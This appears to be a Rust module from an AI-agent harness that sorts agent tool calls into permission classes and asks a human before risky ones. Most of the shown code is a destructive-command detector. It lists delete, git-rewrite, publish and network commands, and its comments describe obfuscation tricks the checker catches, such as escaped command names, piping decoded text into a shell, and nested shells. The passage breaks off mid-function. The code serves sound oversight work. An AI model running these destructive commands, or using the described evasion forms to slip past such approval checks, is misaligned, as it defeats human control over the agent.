//! Permission modes and the approval broker.
//!
//! Every tool call an agent wants to make is classified, then the current mode decides:
//! allow now, deny, or ask the human. Asks go out on one channel (the UI shows an inline
//! Allow / Reject / Always allow card) and the agent blocks until the answer comes back.
//!
//! Two transports reach the broker:
//! * Claude Code headless: `--permission-prompt-tool mcp__seq__approve`. Claude spawns
//!   `seqd mcp-approve --socket <path> --run <id>`, a tiny stdio MCP server
//!   ([`serve_mcp_stdio`]) that forwards each call over a Unix socket to [`ApprovalHub::listen`].
//! * Codex app-server: approval requests are JSON-RPC requests on the child's stdout; the
//!   runner answers them on stdin (see `runner.rs`).
use crate::event::AgentEvent;
use crate::profiles::effective_mode;
use crate::refusal::{Forbidden, Refusal};
use crate::workspace_policy::WorkspacePolicy;
use serde::{Deserialize, Serialize};
use serde_json::{json, Value};
use std::collections::{BTreeMap, HashMap, HashSet};
use std::num::NonZeroU64;
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::{Arc, Mutex};
use tokio::io::AsyncWriteExt;
use tokio::sync::{mpsc, oneshot};

mod lex;
use lex::*;

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize, Default)]
#[serde(rename_all = "snake_case")]
pub enum Mode {
    /// Ask before anything that is not read-only: the floor a workspace ceiling or a friend's run holds to, never offered.
    Ask,
    /// Accept edits: reads and edits inside the run's folder run; every command, network call and edit anywhere else asks.
    Edits,
    /// Reads, edits inside the run's folder and known-safe commands run; network, unknown commands, destructive actions
    /// and edits anywhere else ask.
    #[default]
    Auto,
    /// Full access, in any run of the person's own (one they are at, a routine, a run nobody is at): every classified call
    /// runs at once — a delete, a push, a send — no card, no second pass, and a Pilot's `ask_before` words and the
    /// guardrails do not apply. A team workspace's policy below Skip caps it; what is denied stays denied (a setup or
    /// workspace tool list, a read-only Pilot). A run another machine started keeps the floor: a destructive call still
    /// asks, the person's own data is never written, and no "Always allow" rule answers.
    Skip,
}

impl Mode {
    /// How much a mode lets run unasked, lowest first: a ceiling keeps the lower of two.
    pub fn rank(self) -> u8 {
        match self {
            Mode::Ask => 0,
            Mode::Edits => 1,
            Mode::Auto => 2,
            Mode::Skip => 3,
        }
    }

    pub fn next(self) -> Mode {
        match self {
            Mode::Ask | Mode::Skip => Mode::Edits,
            Mode::Edits => Mode::Auto,
            Mode::Auto => Mode::Skip,
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Decision {
    Allow,
    AllowAlways,
    Deny,
}

impl Decision {
    pub fn allowed(self) -> bool {
        self != Decision::Deny
    }
}

/// A bare decision carries no refusal message; the deny paths that know theirs send it.
impl From<Decision> for (Decision, Option<String>) {
    fn from(d: Decision) -> Self {
        (d, None)
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Class {
    Read,
    Edit,
    SafeTerm,
    Term,
    Web,
    Destructive,
    /// Computer use: the agent sees or drives this person's screen. Asks in Ask and Auto until the
    /// person grants the app for the run ([`computer_policy`]); never answered by an "Always allow" rule.
    Control,
    /// A tool of one of the person's own MCP servers (Settings > Connectors), asked by `seqd connector-run` before the
    /// call reaches the server. Judged like a network or terminal call (Ask and Auto ask, Skip runs it), except that the
    /// first call of each connector and scope in a run asks in Ask and Auto; "Always allow" is per connector and scope
    /// (`connector:<id>:<scope>`), and a send asks in every mode but full autonomy ([`send_asks`]).
    Connector,
}

/// What Auto asks before, in one sentence: every class [`policy`] asks about in Auto, and an edit outside the run's
/// folder. The app and the docs say it wherever Auto is described; `auto_asks_names_what_auto_asks_before` keeps it true.
pub const AUTO_ASKS: &str = "Auto asks before it deletes, pushes, publishes, sends email, goes online, runs a command it does not know, calls a connector, edits outside the folder or uses your screen.";

/// The harness tool an agent calls to ask for `browser` or `computer`, which stay out of its tool list until the person
/// switches them on (Settings) or says yes to this ([`ApprovalHub::request_tools`]). It asks in every mode but an
/// attended Skip, which grants it at once, and a yes is never a rule.
pub const REQUEST_TOOLS: &str = "request_tools";

/// The computer-use tool: one tool with an `action` enum, served by the `seq` server (Claude sees `mcp__seq__computer`).
pub const COMPUTER_TOOL: &str = "computer";

/// The harness's own ask before a run someone else started (a friend's or guest's prompt, a paired computer) writes to
/// its channel's coding threads: `{action, thread_id?, title, prompt?, archived?}`, the action one of message, stop,
/// archive, handoff, delegate, commit, merge or discard. Judged destructive, so that run asks the owner in every mode; the
/// owner's own run is never asked.
pub const THREAD_TOOL: &str = "thread";

/// The `seq` harness calls the harness asks the owner about itself when a run someone else started makes them
/// ([`THREAD_TOOL`]). The agent CLI's own check of such a call lets it through for that run, so the owner sees one card,
/// the one that names the thread.
pub fn harness_asks_owner(tool: &str, input: &Value) -> bool {
    let action = input.get("action").and_then(Value::as_str).map(str::trim);
    match tool.strip_prefix("mcp__seq__") {
        Some("thread") => matches!(action, Some("message" | "stop" | "archive")),
        Some("thread_message" | "thread_archive" | "handoff" | "delegate") => true,
        Some("worktree") => matches!(action, Some("commit" | "merge" | "discard")),
        _ => false,
    }
}

/// The one name in a setup list whose lists share no tool: no real tool has it, so it allows nothing.
pub const NO_TOOL: &str = "(no tool)";

/// True for the computer-use tool under any server prefix (`computer`, `mcp__seq__computer`). A tool of another
/// server with the same name is classed the same way: that only ever asks more.
pub fn is_computer_tool(tool: &str) -> bool {
    tool.rsplit("__")
        .next()
        .is_some_and(|t| t.eq_ignore_ascii_case(COMPUTER_TOOL))
}

/// What a `computer` call does (its `action` field).
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ComputerAction {
    Screenshot,
    Zoom,
    CursorPosition,
    Windows,
    Wait,
    #[serde(alias = "left_click")]
    Click,
    DoubleClick,
    RightClick,
    MiddleClick,
    #[serde(alias = "left_click_drag")]
    Drag,
    #[serde(alias = "mouse_move")]
    Move,
    Scroll,
    Type,
    Key,
    HoldKey,
    FocusWindow,
}

impl ComputerAction {
    /// The call's action; `None` when it is missing or unknown (judged as input, the strictest).
    pub fn of(input: &Value) -> Option<Self> {
        serde_json::from_value(input.get("action")?.clone()).ok()
    }
    /// Looks at the screen without changing anything.
    pub fn reads_only(self) -> bool {
        use ComputerAction::*;
        matches!(self, Screenshot | Zoom | CursorPosition | Windows | Wait)
    }
}

/// The app a `computer` call targets, the key a grant is stored under: its exe, else its app name (lower case). When the
/// harness resolved the window, `target` also carries the exe's `publisher` and `product` (its version information),
/// and the key is all three (`microsoft corporation/notepad/notepad.exe`): a renamed exe from someone else is a new app.
/// `None` (no target named) can never be granted, so every such call asks.
pub fn computer_app(input: &Value) -> Option<String> {
    let t = input.get("target");
    let field = |k: &str| {
        t.and_then(|t| t.get(k))
            .and_then(Value::as_str)
            .map(str::trim)
            .unwrap_or_default()
            .to_lowercase()
    };
    let exe = field("exe");
    if !exe.is_empty()
        && (t.is_some_and(|t| t.get("publisher").is_some() || t.get("product").is_some()))
    {
        return Some(format!("{}/{}/{exe}", field("publisher"), field("product")));
    }
    [
        t.and_then(|t| t.get("exe")),
        t.and_then(|t| t.get("app")),
        input.get("exe"),
        input.get("app"),
    ]
    .into_iter()
    .flatten()
    .find_map(|v| v.as_str().map(str::trim).filter(|s| !s.is_empty()))
    .map(str::to_lowercase)
}

/// Computer use in a run: an app nobody granted asks in Ask and Auto; in a granted app Ask still asks for input
/// (click, type, key) and lets reads pass; Auto and Skip let a granted app's known actions run.
pub fn computer_policy(mode: Mode, action: Option<ComputerAction>, granted: bool) -> Policy {
    match (granted, mode, action) {
        (_, Mode::Skip, _) => Policy::Allow,
        (false, _, _) | (true, _, None) => Policy::Ask,
        (true, Mode::Ask, Some(a)) if !a.reads_only() => Policy::Ask,
        (true, _, Some(_)) => Policy::Allow,
    }
}

/// Classify a tool call by Claude tool name (or Codex item kind) and its input, with no run folder known: a command's
/// absolute paths are never taken as inside one ([`classify_in`]).
pub fn classify(tool: &str, input: &Value) -> Class {
    classify_in(tool, input, None)
}

/// [`classify`] for a run whose folder is `root`: a project runner or `cd` that names an absolute path under it can still
/// be [`Class::SafeTerm`], and a shell write to a file under it is [`Class::Edit`] ([`script_class`]).
pub fn classify_in(tool: &str, input: &Value, root: Option<&std::path::Path>) -> Class {
    classify_at(
        tool,
        input,
        Place {
            root,
            scratch: None,
        },
    )
}

/// Where a run works: its folder, and the folder its agent CLI keeps its own scratch files in
/// ([`ApprovalHub::set_run_scratch`]). Both are inside bounds for Auto: a path under either is the run's own.
#[derive(Debug, Clone, Copy, Default)]
struct Place<'a> {
    root: Option<&'a std::path::Path>,
    scratch: Option<&'a std::path::Path>,
}

/// Whether `p` is written as an absolute path (a drive with a separator, or a rooted one).
fn is_absolute_like(p: &str) -> bool {
    let b = p.as_bytes();
    let drive = b.len() >= 3 && b[1] == b':' && b[0].is_ascii_alphabetic();
    (drive && matches!(b[2], b'/' | 0x5c)) || p.starts_with(['/', char::from(0x5c)])
}

/// Whether the absolute path `p` resolves under `scratch` (canonicalised here) through the file system's links
/// ([`resolve_in`]). A relative path is never the scratch folder's: a command runs in the run's folder.
fn inside_scratch(p: &str, scratch: Option<&std::path::Path>) -> bool {
    let Some(scratch) = scratch.and_then(|s| std::fs::canonicalize(s).ok()) else {
        return false;
    };
    is_absolute_like(p) && resolve_in(&scratch, p).is_some_and(|full| full.starts_with(&scratch))
}

/// The shell a command is written for. Claude's `Bash` tool and Codex run a POSIX shell; Claude's `PowerShell` tool (on
/// Windows) runs PowerShell, which quotes, escapes and redirects differently: read with the POSIX rules, `"a\" ; x ; "\"`
/// is one quoted word, while PowerShell runs `x`.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Shell {
    Posix,
    PowerShell,
}

impl Shell {
    fn of(tool: &str) -> Shell {
        if tool.eq_ignore_ascii_case("powershell") {
            Shell::PowerShell
        } else {
            Shell::Posix
        }
    }
}

const TEAMMATE_MEMORY: &str = "mcp__seq__teammate_memory";
const TEAM: &str = "mcp__seq__team";

/// The `seq` harness tools that hold the person's own data: memory, workspace and chats.
fn is_seq_data_tool(tool: &str) -> bool {
    matches!(
        tool,
        "mcp__seq__memory"
            | "mcp__seq__memory_read"
            | "mcp__seq__memory_write"
            | "mcp__seq__workspace"
            | "mcp__seq__chats"
    )
}

/// A call of the `seq` harness that only reads the person's own data in this app (ticket 80): `chats` (their chats),
/// `workspace` (a teammate's direct message) and a memory search. The harness refuses these to a peer's run and to a
/// run nobody here asked; this class only keeps the person's own chat from being asked about them.
///
/// An explicit `(tool, action)` allow-list: any other action of these tools (a memory write or forget, a workspace action
/// that is not a view, a missing or non-string `action`) is not a read here and falls through to the mode's rules.
pub fn is_private_read(tool: &str, input: &Value) -> bool {
    let action = input.get("action").and_then(Value::as_str);
    matches!(
        (tool, action),
        ("mcp__seq__chats", Some("list" | "search" | "read"))
            | (
                "mcp__seq__workspace",
                Some("search" | "control" | "usage" | "chats")
            )
            | ("mcp__seq__memory", Some("search"))
            | ("mcp__seq__memory_read", None)
    )
}

/// An agent's own file-editing tool (Claude's, Codex's file change), whose call names the paths it writes ([`edit_paths`]).
pub(crate) fn is_edit_tool(tool: &str) -> bool {
    matches!(
        tool,
        "Edit" | "Write" | "MultiEdit" | "NotebookEdit" | "fileChange" | "applyPatch"
    )
}

fn classify_at(tool: &str, input: &Value, place: Place) -> Class {
    if is_computer_tool(tool) {
        return Class::Control;
    }
    if tool == crate::connectors::APPROVAL_TOOL {
        return Class::Connector;
    }
    // The agent CLI's own check of a connector's tool (Claude `mcp__seqc_<name>__<tool>`) lets it through: the wrapper
    // asks with the connector and the call in hand.
    if tool.starts_with(&format!("mcp__{}", crate::connectors::SERVER_PREFIX)) {
        return Class::Read;
    }
    let cmd = input
        .get("command")
        .and_then(Value::as_str)
        .unwrap_or_default()
        .trim();
    match tool {
        "delete" => Class::Destructive,
        "read" => Class::Read,
        "edit" if edit_paths(input).is_some_and(|paths| !paths.is_empty()) => Class::Edit,
        "execute" if !cmd.is_empty() => classify_command(cmd, Shell::Posix, place),
        "Read" | "Glob" | "Grep" | "LS" | "TodoWrite" | "NotebookRead" => Class::Read,
        _ if is_edit_tool(tool) => Class::Edit,
        "WebFetch" | "WebSearch" => Class::Web,
        // The harness browser tools ask as `browser` with the step they are about to take (`seq_mcp::browser`): a new
        // domain is a network call, a submit, a download or a script run in the page is destructive, the rest reads.
        // The agent CLI's own check of the same calls (`mcp__seq__browser_*`) lets them through: the harness asks with
        // the host and the action in hand.
        "browser" => match input.get("action").and_then(Value::as_str) {
            Some("open") => Class::Web,
            // `sign_in` is asked through `ask_person` (it waits on the person in every mode); judged here only if it
            // reaches the plain path.
            Some("submit" | "download" | "evaluate" | "sign_in") => Class::Destructive,
            _ => Class::Read,
        },
        t if t == "mcp__seq__browser" || t.starts_with("mcp__seq__browser_") => Class::Read,
        // Opening an empty sub-thread changes no files and starts no run; the work it later asks for is judged there.
        "mcp__seq__thread_child" => Class::Read,
        // The harness `request_tools` tool asks inside the call, with the tool it wants in hand; the agent CLI's own check
        // of the same call (`mcp__seq__request_tools`) lets it through.
        REQUEST_TOOLS => Class::Destructive,
        "mcp__seq__request_tools" => Class::Read,
        // A Pilot an agent asks to create: Ask and Auto put the name and agent on a card; Skip runs it (the owner's rule).
        "bot_create" => Class::Destructive,
        "mcp__seq__bot_create" => Class::Read,
        THREAD_TOOL => Class::Destructive,
        // The harness's read-only views of the person's own data (ticket 80): they change nothing, so Ask and Auto never
        // stop for them. A peer's run still asks the person here ([`is_private_read`]).
        _ if is_private_read(tool, input) => Class::Read,
        // Claude Code's own stop of a command or task it started in the background, by the id it gave it: only ever one
        // of the run's own (an app run stops the server it started this way).
        "KillShell" | "KillBash" | "TaskStop" => Class::SafeTerm,
        _ if !cmd.is_empty() => classify_command(cmd, Shell::of(tool), place),
        _ => Class::Term,
    }
}

fn classify_command(cmd: &str, shell: Shell, place: Place) -> Class {
    const NETWORK: &[&str] = &[
        "curl",
        "wget",
        "git fetch",
        "git pull",
        "git clone",
        "npm install",
        "pnpm install",
        "pip install",
        "ssh",
        "scp",
    ];
    // First: the destructive floor, in any command the shell would run ([`destroys`]).
    if destroys(cmd, shell) {
        return Class::Destructive;
    }
    // Before the network names: an HTTP check of this machine's loopback is a read ([`fetches_loopback`]).
    if let Some(class) = script_class(cmd, shell, place) {
        return class;
    }
    if NETWORK.iter().any(|n| cmd.starts_with(n)) {
        return Class::Web;
    }
    if shell == Shell::PowerShell && powershell_downloads(cmd) {
        return Class::Web;
    }
    Class::Term
}

/// Commands that delete files, empty them or overwrite a disk, whatever their arguments. In every shell: Windows' `del`,
/// `erase` and `rd` are reached from any of them (`cmd /c`), and a shell on Windows finds `RM.exe` for `rm`.
const DELETES: &[&str] = &[
    "rm", "rmdir", "unlink", "shred", "truncate", "dd", "rimraf", "del", "erase", "rd",
];

/// PowerShell's own deletes, by cmdlet and alias (its `rm`, `rmdir`, `del`, `erase` and `rd` are in [`DELETES`]).
const PS_DELETES: &[&str] = &[
    "remove-item",
    "ri",
    "clear-content",
    "clc",
    "clear-item",
    "cli",
    "clear-recyclebin",
];

/// Commands that send mail.
const SENDS: &[&str] = &["sendmail", "mail", "mailx"];

/// Commands that run the command written in their arguments (`sudo rm x`, `timeout 5 rm x`, `npx rimraf x`). Their own
/// options differ and some take values, so every argument that is not an option is judged as where that command may start
/// ([`Judge::tails`]): `nice -n 5 rm x` is judged as `5 rm x`, `rm x` and `x`.
const RUNNERS: &[&str] = &[
    "sudo",
    "doas",
    "env",
    "command",
    "builtin",
    "exec",
    "time",
    "nice",
    "nohup",
    "timeout",
    "stdbuf",
    "ionice",
    "chrt",
    "taskset",
    "setsid",
    "busybox",
    "flock",
    "su",
    "runuser",
    "strace",
    "ltrace",
    "unbuffer",
    "caffeinate",
    "chroot",
    "nsenter",
    "unshare",
    "firejail",
    "xvfb-run",
    "winpty",
    "npx",
    "pnpx",
    "bunx",
    "cross-env",
    "dotenv",
    "parallel",
];

/// Commands that run a script given as their arguments joined by spaces: `watch`, `ssh` (on the other machine) and
/// `Start-Process` (PowerShell, and cmd's `start`), judged from every argument that is not an option.
const SCRIPT_RUNNERS: &[&str] = &["watch", "ssh", "start-process", "saps", "start"];

/// POSIX shells, which run the script given with `-c`, or read one on their input when given no file.
const SHELLS: &[&str] = &[
    "sh", "bash", "zsh", "dash", "ksh", "mksh", "ash", "yash", "fish",
];

/// SQL clients, whose arguments and input are SQL ([`Judge::command`]).
const SQL_CLIENTS: &[&str] = &[
    "psql",
    "mysql",
    "mariadb",
    "sqlite3",
    "sqlite",
    "sqlcmd",
    "duckdb",
    "clickhouse-client",
];

/// The most commands one delete check judges; a script that needs more (one built to be slow to read) stops.
const BUDGET: u32 = 10_000;

/// Whether a shell command does what the destructive floor covers anywhere in it: the set Ask and Auto ask about, and a
/// run another computer or person started asks about in every mode. A [`Mode::Skip`] run of the person's own runs all of
/// it at once, attended or not (a routine, a run nobody is at): `request_why` answers it before [`policy`]. This
/// is the one definition of that set ([`Class::Destructive`]). Judged on every command the shell would run
/// ([`commands`]): each command of every list and pipeline, on any separator (`;`, `&&`, `||`, `|`, `&`, new lines, a
/// continued line), in every command and process substitution, backquoted command, subshell, group, function body,
/// compound command and PowerShell script block, in a script handed to a shell (`sh -c`, `bash <<'EOF'`, `echo .. | sh`,
/// `eval`, `trap`, `pwsh -c`, `cmd /c`, `iex`, `git -c`) and behind a command that runs another (`xargs`, `find -exec`,
/// [`RUNNERS`], [`SCRIPT_RUNNERS`]). A
/// here-document's lines and quoted strings are data unless a shell or SQL client reads them; a command's name is taken
/// as it runs (`\rm`, `'rm'`, `/bin/rm`, `FOO=1 rm`, `$'\x72m'` are `rm`), and one only known when it runs (`$RM`,
/// `$(which rm)`) stops.
///
/// The set:
/// * Deletes: [`DELETES`] (`rm`, `rmdir`, `unlink`, `shred`, `truncate`, `dd`, `rimraf`, `del`, `erase`, `rd`), `mkfs*`,
///   PowerShell's [`PS_DELETES`] and `ForEach-Object Delete`, `find -delete`, `rsync --delete*` and
///   `--remove-source-files`; SQL `DROP TABLE`, `DROP DATABASE`, `DROP SCHEMA`, `TRUNCATE TABLE` and `DELETE FROM`
///   given to a SQL client ([`SQL_CLIENTS`]).
/// * Git that destroys history or work not yet committed ([`Judge::git`]): `push`, `clean`, `reset --hard`, `checkout`
///   that discards (`--`, `.`, `-f`, a path after a commit), `restore` of the work tree, `switch --discard-changes`,
///   `branch -d`/`-D`/`-f`, `tag -d`/`-f`, `stash drop`/`clear`, `rm` (but `rm --cached`), `reflog expire`/`delete`,
///   `gc --prune`, `prune`, `filter-branch`, `filter-repo`, `update-ref -d`, `worktree remove`; and a command in a
///   `git -c` value (`core.pager`, an `alias.x=!..`).
/// * Sends: `git push`, `gh pr merge`, any `gh <thing> delete` and `gh api` with `DELETE`, `npm`/`pnpm`/`yarn`/`bun
///   publish` and `unpublish`, `cargo publish`, [`SENDS`].
///
/// Decided and not in the set: a redirection (`> f`, `: > f`) and `tee`, which overwrite as the Write tool does and which
/// Skip runs; `mv` and `cp` onto an existing file, for the same reason; `git rm --cached`, which leaves the file;
/// `git commit --amend`, `git rebase` and a soft or mixed `git reset`, whose commits stay in the reflog; `git checkout
/// <one name>`, which refuses to overwrite changes (a lone file name there does discard its changes: not told apart from
/// a branch). Not judged, because what they run is not in the command: a script file (`bash x.sh`, `python x.py`,
/// `npm run clean`), inline code of another language (`python -c`, `node -e`), and a script piped from anything but
/// `echo`, `printf`, `cat` or a here-document (`curl .. | sh`). A shell fed by one of those is judged by what it prints,
/// decoded as `printf` and `echo -e` decode it (`printf '\x72m' | sh` is `rm`); one whose output a variable, a
/// substitution or a file decides (`echo $X | sh`, `cat x.sh | sh`, `sh < x.sh`, `sh <<< "$X"`) stops, as a name only
/// known when it runs does. PowerShell runs text in more ways than a script shows
/// (`[scriptblock]::Create`, `Start-Job`), so `Remove-Item` and a .NET `Delete(` named anywhere in it count, a string
/// included. Also not in the set: other tools' own deletes (`docker rm`, `kubectl delete`, `cargo clean`, `npm
/// uninstall`) and a git alias defined in a config file. A script nested deeper than [`MAX_DEPTH`] stops, whatever it
/// says; one that cannot be read for another reason ([`commands`] is `None`) stops when any word in it names the set
/// ([`unread_destroys`]).
fn destroys(cmd: &str, shell: Shell) -> bool {
    let budget = std::cell::Cell::new(BUDGET);
    Judge {
        shell,
        depth: 0,
        budget: &budget,
    }
    .script(cmd)
}

/// How [`destroys`] reads one tool call: the shell of the script in hand, how deep it is in scripts inside scripts, and
/// how many more commands it may judge.
#[derive(Clone, Copy)]
struct Judge<'a> {
    shell: Shell,
    depth: usize,
    budget: &'a std::cell::Cell<u32>,
}

impl<'a> Judge<'a> {
    /// The same check for a script inside this one, run by `shell`.
    fn deeper(self, shell: Shell) -> Judge<'a> {
        Judge {
            shell,
            depth: self.depth + 1,
            ..self
        }
    }

    /// A script's text (the tool call's command, or a script it hands to a shell).
    fn script(self, cmd: &str) -> bool {
        if self.depth > MAX_DEPTH {
            return true;
        }
        if self.shell == Shell::PowerShell {
            let l = cmd.to_ascii_lowercase();
            if l.contains("remove-item") || l.contains(".delete(") || l.contains("::delete(") {
                return true;
            }
        }
        match read_commands(cmd, self.shell, self.depth) {
            Ok(s) => self.read(&s),
            // P2 (ticket 48): its words need not name the set (`$X build` 17 substitutions deep), so it stops, as a script
            // handed on past the depth does above.
            Err(Unread::TooDeep) => true,
            Err(Unread::Other) => unread_destroys(cmd),
        }
    }

    /// Every command of a script read by [`commands`], and of the scripts inside it. A command is given what it reads on
    /// its input ([`fed`]).
    fn read(self, s: &Script) -> bool {
        s.inner.iter().any(|i| self.read(i))
            || s.parts
                .iter()
                .enumerate()
                .any(|(n, p)| self.command(&p.words, &fed(&s.parts, n, self.shell)))
    }

    /// One command: its words, and what it reads on its input when that is known here.
    fn command(self, words: &[Word], input: &Fed) -> bool {
        let left = self.budget.get();
        if left == 0 {
            return true;
        }
        self.budget.set(left - 1);
        let ps = self.shell == Shell::PowerShell;
        // A POSIX `{` or `}` opens or closes a group or a function's body: a command starts after it.
        if !ps {
            let brace = |w: &Word| !w.quoted && matches!(w.text.as_str(), "{" | "}");
            if let Some(k) = words.iter().position(brace) {
                return self.command(&words[..k], input) || self.command(&words[k + 1..], input);
            }
        }
        let (words, called) = command_start(words, ps);
        let Some((first, args)) = words.split_first() else {
            return false;
        };
        let Some(name) = run_name(first) else {
            // A name only known when it runs. In PowerShell a value there (`$x`, `(..)`) is printed, and run only by `&`.
            return !ps || called;
        };
        let a: Vec<&str> = args.iter().map(|w| w.text.as_str()).collect();
        // The first argument that is not an option (nor a toolchain, `cargo +nightly`).
        let first_arg = a.iter().position(|x| !x.starts_with(['-', '+']));
        let script = |words: &[Word]| {
            words
                .iter()
                .map(|w| w.text.as_str())
                .collect::<Vec<_>>()
                .join(" ")
        };
        match name.as_str() {
            n if DELETES.contains(&n) || SENDS.contains(&n) || n.starts_with("mkfs") => true,
            n if ps && PS_DELETES.contains(&n) => true,
            "foreach-object" | "%" | "foreach" if ps => {
                a.iter().any(|x| x.eq_ignore_ascii_case("delete"))
            }
            "git" => self.git(args),
            "gh" => {
                matches!(a.as_slice(), ["pr", "merge", ..])
                    || a.get(1) == Some(&"delete")
                    || (a.first() == Some(&"api")
                        && a.iter().zip(a.iter().skip(1)).any(|(o, v)| {
                            matches!(*o, "-X" | "--method") && v.eq_ignore_ascii_case("delete")
                        }))
                    || a.iter().any(|x| {
                        x.eq_ignore_ascii_case("-XDELETE")
                            || x.eq_ignore_ascii_case("--method=DELETE")
                    })
            }
            "npm" | "pnpm" | "yarn" | "bun" => match first_arg.map(|k| (k, a[k])) {
                Some((_, "publish" | "unpublish")) => true,
                Some((k, "npm")) => matches!(a.get(k + 1), Some(&("publish" | "unpublish"))),
                Some((k, "exec" | "x" | "dlx")) => self.tails(&args[k + 1..], input),
                _ => false,
            },
            "cargo" => first_arg.is_some_and(|k| a[k] == "publish"),
            "uv" | "poetry" | "pipenv" | "pdm" | "hatch" | "conda" | "bundle" | "rye" => {
                match first_arg {
                    Some(k) if matches!(a[k], "run" | "exec") => self.tails(&args[k + 1..], input),
                    _ => false,
                }
            }
            "rsync" => a
                .iter()
                .any(|x| x.starts_with("--delete") || *x == "--remove-source-files"),
            "find" => self.find(args),
            "xargs" => self.xargs(args),
            n if SQL_CLIENTS.contains(&n) => {
                let text = format!("{} {}", a.join(" "), input.joined()).to_lowercase();
                let text = text.split_whitespace().collect::<Vec<_>>().join(" ");
                [
                    "drop table",
                    "drop database",
                    "drop schema",
                    "truncate table",
                    "delete from",
                ]
                .iter()
                .any(|d| text.contains(d))
            }
            "eval" => {
                args.iter().any(|w| w.dynamic) || self.deeper(self.shell).script(&script(args))
            }
            // `trap '<script>' EXIT`: the script runs later, when the signal comes.
            "trap" if !ps => first_arg
                .is_some_and(|k| args[k].dynamic || self.deeper(self.shell).script(&args[k].text)),
            "iex" | "invoke-expression" if ps => {
                let code: Vec<&Word> = args
                    .iter()
                    .filter(|w| w.quoted || !w.text.eq_ignore_ascii_case("-command"))
                    .collect();
                if code.iter().any(|w| w.dynamic) {
                    return true;
                }
                let text = code
                    .iter()
                    .map(|w| w.text.as_str())
                    .collect::<Vec<_>>()
                    .join(" ");
                if text.is_empty() {
                    input.runs(|i| self.deeper(self.shell).script(i))
                } else {
                    self.deeper(self.shell).script(&text)
                }
            }
            n if SHELLS.contains(&n) => self.shell_runs(args, input),
            "powershell" | "pwsh" => self.powershell_runs(args, input),
            "cmd" => {
                let Some(k) = a.iter().position(|x| {
                    let l = x.to_ascii_lowercase();
                    ["/c", "/k", "/r", "//c", "//k"]
                        .iter()
                        .any(|o| l.starts_with(o))
                }) else {
                    return false;
                };
                if args[k..].iter().any(|w| w.dynamic) {
                    return true;
                }
                // cmd's own lists (`&`, `&&`, `||`, `|`) and quotes read close enough as a POSIX shell's.
                let flag = a[k].trim_start_matches('/');
                let text = format!("{} {}", &flag[1..], script(&args[k + 1..]));
                self.deeper(Shell::Posix).script(&text)
            }
            n if SCRIPT_RUNNERS.contains(&n) => {
                let text: Vec<String> = args.iter().map(|w| w.text.replace(',', " ")).collect();
                (0..text.len()).any(|k| {
                    !text[k].starts_with('-')
                        && self.deeper(self.shell).script(&text[k..].join(" "))
                })
            }
            n if RUNNERS.contains(&n) => {
                // `command -v rm` only says where `rm` is.
                if matches!(n, "command" | "builtin") && a.iter().any(|x| matches!(*x, "-v" | "-V"))
                {
                    return false;
                }
                // A script given as an option's value: `su -c`, `flock -c`, `env -S`.
                let given = a.iter().zip(args.iter().skip(1)).any(|(o, v)| {
                    matches!(*o, "-c" | "--command" | "-S" | "--split-string")
                        && matches!(n, "su" | "runuser" | "flock" | "env")
                        && (v.dynamic || self.deeper(self.shell).script(&v.text))
                });
                given || self.tails(args, input)
            }
            _ => false,
        }
    }

    /// The command a [`RUNNERS`] command runs, judged from each of its arguments that is not an option; it reads the
    /// runner's input (`.. | sudo sh`).
    fn tails(self, args: &[Word], input: &Fed) -> bool {
        (0..args.len()).any(|k| {
            (args[k].dynamic || !args[k].text.starts_with('-')) && self.command(&args[k..], input)
        })
    }

    /// `find`: `-delete`, or a command run by `-exec`, `-execdir`, `-ok` or `-okdir` (up to its `;` or `+`) in the set.
    fn find(self, args: &[Word]) -> bool {
        let mut i = 0;
        while let Some(w) = args.get(i) {
            match w.text.as_str() {
                "-delete" => return true,
                "-exec" | "-execdir" | "-ok" | "-okdir" => {
                    let end = args[i + 1..]
                        .iter()
                        .position(|w| matches!(w.text.as_str(), ";" | "+"))
                        .map_or(args.len(), |n| i + 1 + n);
                    if self.command(&args[i + 1..end], &Fed::Nothing) {
                        return true;
                    }
                    i = end;
                }
                _ => {}
            }
            i += 1;
        }
        false
    }

    /// `xargs`: the command it runs, after its options (some take a value); with none it runs `echo`.
    fn xargs(self, args: &[Word]) -> bool {
        const TAKES_VALUE: &[&str] = &[
            "-I",
            "-L",
            "-n",
            "-P",
            "-s",
            "-d",
            "-E",
            "-a",
            "--arg-file",
            "--delimiter",
            "--max-args",
            "--max-procs",
            "--max-lines",
            "--max-chars",
            "--process-slot-var",
        ];
        let mut i = 0;
        while let Some(w) = args.get(i) {
            let t = w.text.as_str();
            if t == "--" {
                i += 1;
                break;
            }
            if w.dynamic || !t.starts_with('-') || t == "-" {
                break;
            }
            i += if TAKES_VALUE.contains(&t) { 2 } else { 1 };
        }
        self.command(args.get(i..).unwrap_or_default(), &Fed::Nothing)
    }

    /// A POSIX shell: the script given with `-c` (in an option cluster such as `-lc`), else the script it reads on its
    /// input when it is given no file (or `-s`). A script file is not judged.
    fn shell_runs(self, args: &[Word], input: &Fed) -> bool {
        let (mut i, mut c, mut s) = (0, false, false);
        while let Some(w) = args.get(i) {
            let t = w.text.as_str();
            if t == "--" || t == "-" {
                i += 1;
                break;
            }
            if w.dynamic || !(t.starts_with('-') || t.starts_with('+')) {
                break;
            }
            if matches!(t, "-o" | "+o" | "-O" | "+O" | "--rcfile" | "--init-file") {
                i += 2;
                continue;
            }
            if !t.starts_with("--") {
                c |= t.contains('c');
                s |= t.contains('s');
            }
            i += 1;
        }
        let rest = args.get(i..).unwrap_or_default();
        let posix = self.deeper(Shell::Posix);
        match (c, rest.first()) {
            (true, Some(w)) => w.dynamic || posix.script(&w.text),
            (true, None) => false,
            (false, Some(_)) if !s => false,
            (false, _) => input.runs(|i| posix.script(i)),
        }
    }

    /// `powershell` and `pwsh`: the script after `-Command` (or any shortening of it, `-c`), else, with no `-File`, every
    /// argument after the options (Windows PowerShell runs them as a command); `-EncodedCommand` is not read here and
    /// stops; `-Command -` or nothing reads the script on its input.
    fn powershell_runs(self, args: &[Word], input: &Fed) -> bool {
        const TAKES_VALUE: &[&str] = &[
            "executionpolicy",
